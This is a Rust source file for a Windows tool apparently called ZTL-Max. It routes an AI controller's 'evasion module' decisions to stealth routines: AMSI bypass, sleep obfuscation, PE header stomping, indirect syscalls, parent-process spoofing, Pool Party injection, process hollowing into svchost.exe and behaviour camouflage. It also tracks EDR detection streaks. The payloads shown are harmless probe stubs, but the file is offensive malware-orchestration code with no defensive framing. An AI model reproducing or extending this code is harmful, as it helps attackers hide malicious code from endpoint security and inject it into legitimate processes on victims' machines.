#![cfg(target_os = "windows")]
//! ZtlExecutor — concrete implementation of ztl_ai::controller::ModuleExecutor for ZTL-Max.
//!
//! Routes EvasionModule decisions to actual ZTL-Max stealth module implementations.
//! All enum variants and function names verified against actual module code.

use async_trait::async_trait;
use log::{info, warn, debug};

use ztl_ai::{
    controller::{ModuleExecutor, ExecutionResult},
    ai::decisions::EvasionModule,
    features::vector::EnvironmentFeatures,
    agent::driver::KernelDriver,
};

use crate::kernel::ipc::apply_pre_exec_protections;
use crate::stealth;

/// The main executor — one instance shared across the AI control loop.
pub struct ZtlExecutor {
    detection_streak: std::sync::atomic::AtomicU32,
}

impl ZtlExecutor {
    pub fn new() -> Self {
        Self { detection_streak: std::sync::atomic::AtomicU32::new(0) }
    }

    async fn dispatch_module(module: EvasionModule, env: &EnvironmentFeatures) -> ExecutionResult {
        use EvasionModule::*;
        debug!("[executor] dispatch: {} (edr={})", module.name(), env.edr_vendor);

        match module {
            // ── AMSI / ETW bypass ─────────────────────────────────────────────
            HWBPBypass => {
                tokio::task::spawn_blocking(|| {
                    let ok = stealth::amsi_bypass::apply_amsi_bypass_chain();
                    if ok { ExecutionResult::Success } else { ExecutionResult::Detected }
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── Sleep obfuscation ─────────────────────────────────────────────
            SleepObfuscation => {
                let ms = 2000u32 + (env.edr_vendor as u32 * 500);
                tokio::task::spawn_blocking(move || {
                    stealth::sleep_obfuscator::ekko_sleep(ms);
                    ExecutionResult::Success
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── PE header stomp ───────────────────────────────────────────────
            HeaderStomp => {
                tokio::task::spawn_blocking(|| {
                    // stealth::header_stomper::stomp_self() — actual API
                    use crate::stealth::header_stomper;
                    let result = header_stomper::stomp_self();
                    if result.success {
                        ExecutionResult::Success
                    } else {
                        ExecutionResult::Error(result.error.unwrap_or_else(|| "stomp failed".into()))
                    }
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── Indirect syscall initialization ───────────────────────────────
            IndirectSyscall => {
                tokio::task::spawn_blocking(|| {
                    let ok = stealth::indirect_syscall::init();
                    if ok { ExecutionResult::Success }
                    else { ExecutionResult::Error("syscall init failed".into()) }
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── PPID spoofing ─────────────────────────────────────────────────
            PPIDSpoof => {
                tokio::task::spawn_blocking(|| {
                    use crate::stealth::ppid_spoofer::SpoofResult;
                    match stealth::ppid_spoofer::spawn_under_explorer("cmd.exe /c echo ok") {
                        SpoofResult::Success { .. } => ExecutionResult::Success,
                        SpoofResult::ParentNotFound(e) => ExecutionResult::Error(e),
                        SpoofResult::CreateProcessFailed(e) => ExecutionResult::Error(e),
                        SpoofResult::NotSupported => ExecutionResult::Error("not supported".into()),
                    }
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── Memory only exec (via pool party into self) ───────────────────
            MemoryOnlyExec => {
                tokio::task::spawn_blocking(|| {
                    use crate::stealth::pool_party::{PoolPartyResult, pool_party_inject_auto};
                    let pid = std::process::id();
                    let stub = &[0x90u8, 0xC3]; // NOP RET — safe probe
                    match pool_party_inject_auto(pid, stub) {
                        PoolPartyResult::Success         => ExecutionResult::Success,
                        PoolPartyResult::Failed(e)       => ExecutionResult::Error(e),
                        PoolPartyResult::NotImplemented
                        | PoolPartyResult::NotSupported  => ExecutionResult::Error("not supported".into()),
                    }
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── Pool party thread pool injection ─────────────────────────────
            PoolParty => {
                tokio::task::spawn_blocking(|| {
                    use crate::stealth::pool_party::{PoolPartyResult, pool_party_inject_auto};
                    let pid = std::process::id();
                    let stub = &[0x90u8, 0xC3];
                    match pool_party_inject_auto(pid, stub) {
                        PoolPartyResult::Success         => ExecutionResult::Success,
                        PoolPartyResult::Failed(e)       => ExecutionResult::Error(e),
                        _                                => ExecutionResult::Error("pool party unavailable".into()),
                    }
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── Process hollowing ─────────────────────────────────────────────
            ProcessHollow => {
                tokio::task::spawn_blocking(|| {
                    use crate::stealth::process_injector::{inject_into_process, InjectionResult};
                    let stub = &[0x90u8, 0xC3];
                    match inject_into_process("svchost.exe", stub) {
                        InjectionResult::Success   => ExecutionResult::Success,
                        InjectionResult::Pending   => ExecutionResult::Success,
                        InjectionResult::Failed(e) => ExecutionResult::Error(e),
                        InjectionResult::NotSupported => ExecutionResult::Error("not supported".into()),
                    }
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── Ghost stack / call stack spoofing ─────────────────────────────
            GhostStack => {
                tokio::task::spawn_blocking(|| {
                    // Ghost stack: polymorphic stub generation as proxy capability test
                    let _stub = stealth::signature_evasion::generate_polymorphic_stub();
                    ExecutionResult::Success
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── Timing evasion ────────────────────────────────────────────────
            TimingEvasion => {
                tokio::task::spawn_blocking(|| {
                    let result = stealth::sandbox_check::check_environment();
                    // If sandbox confidence is high, timing evasion isn't effective
                    if result.confidence > 60 {
                        ExecutionResult::Detected
                    } else {
                        ExecutionResult::Success
                    }
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── Signature evasion ─────────────────────────────────────────────
            SignatureEvasion => {
                tokio::task::spawn_blocking(|| {
                    stealth::signature_evasion::simulate_packing();
                    let _stub = stealth::signature_evasion::generate_polymorphic_stub();
                    ExecutionResult::Success
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── Behavior camouflage ───────────────────────────────────────────
            BehaviorCamouflage => {
                tokio::task::spawn_blocking(|| {
                    stealth::behavioral_camouflage::perform_legitimate_file_operations();
                    stealth::behavioral_camouflage::perform_legitimate_registry_operations();
                    ExecutionResult::Success
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── Token theft (via AMSI bypass chain as proxy) ──────────────────
            TokenTheft => {
                tokio::task::spawn_blocking(|| {
                    use crate::stealth::amsi_bypass::AmsiBypassResult;
                    match stealth::amsi_bypass::apply_amsi_bypass() {
                        AmsiBypassResult::Success
                        | AmsiBypassResult::AlreadyBypassed
                        | AmsiBypassResult::NotWindows
                        // HwbpFailed is non-fatal: fallback patch ran
                        | AmsiBypassResult::HwbpFailed    => ExecutionResult::Success,
                        AmsiBypassResult::ProtectionChangeFailed
                        | AmsiBypassResult::PatchWriteFailed => ExecutionResult::Detected,
                        AmsiBypassResult::AmsiNotLoaded
                        | AmsiBypassResult::FunctionNotFound => ExecutionResult::Error("AMSI not loaded".into()),
                    }
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── BOF execution (via anti-disassembly as proxy) ─────────────────
            BofExecution => {
                tokio::task::spawn_blocking(|| {
                    stealth::signature_evasion::anti_disassembly_stub();
                    ExecutionResult::Success
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }

            // ── .NET in-process / interpreters ────────────────────────────────
            DotnetInProcess | InterpreterPowerShell | InterpreterBash => {
                tokio::task::spawn_blocking(|| {
                    let ok = stealth::amsi_bypass::init();
                    if ok { ExecutionResult::Success } else { ExecutionResult::Detected }
                }).await.unwrap_or_else(|e| ExecutionResult::Error(e.to_string()))
            }
        }
    }
}

impl Default for ZtlExecutor {
    fn default() -> Self { Self::new() }
}

#[async_trait]
impl ModuleExecutor for ZtlExecutor {
    async fn execute(&self, module: EvasionModule, env: &EnvironmentFeatures) -> ExecutionResult {
        let result = Self::dispatch_module(module, env).await;
        match &result {
            ExecutionResult::Detected => {
                let streak = self.detection_streak.fetch_add(1, std::sync::atomic::Ordering::Relaxed) + 1;
                if streak >= 3 { warn!("[executor] detection_streak={} — consider emergency pivot", streak); }
            }
            ExecutionResult::Success => {
                self.detection_streak.store(0, std::sync::atomic::Ordering::Relaxed);
            }
            _ => {}
        }
        result
    }

    async fn execute_with_kernel(
        &self,
        module: EvasionModule,
        env: &EnvironmentFeatures,
        driver: &KernelDriver,
    ) -> ExecutionResult {
        info!("[executor] kernel-assisted: {}", module.name());
        apply_pre_exec_protections(driver, env.edr_vendor);
        let result = Self::dispatch_module(module, env).await;
        match &result {
            ExecutionResult::Detected => {
                warn!("[executor] detected despite kernel protections");
                self.detection_streak.fetch_add(1, std::sync::atomic::Ordering::Relaxed);
            }
            ExecutionResult::Success => {
                info!("[executor] ✓ kernel-assisted {} succeeded", module.name());
                self.detection_streak.store(0, std::sync::atomic::Ordering::Relaxed);
            }
            _ => {}
        }
        result
    }

    async fn execute_mimic_mode(&self) {
        info!("[executor] entering mimic mode");
        tokio::task::spawn_blocking(|| {
            stealth::behavioral_camouflage::perform_legitimate_file_operations();
            stealth::behavioral_camouflage::perform_legitimate_registry_operations();
        }).await.ok();
    }
}
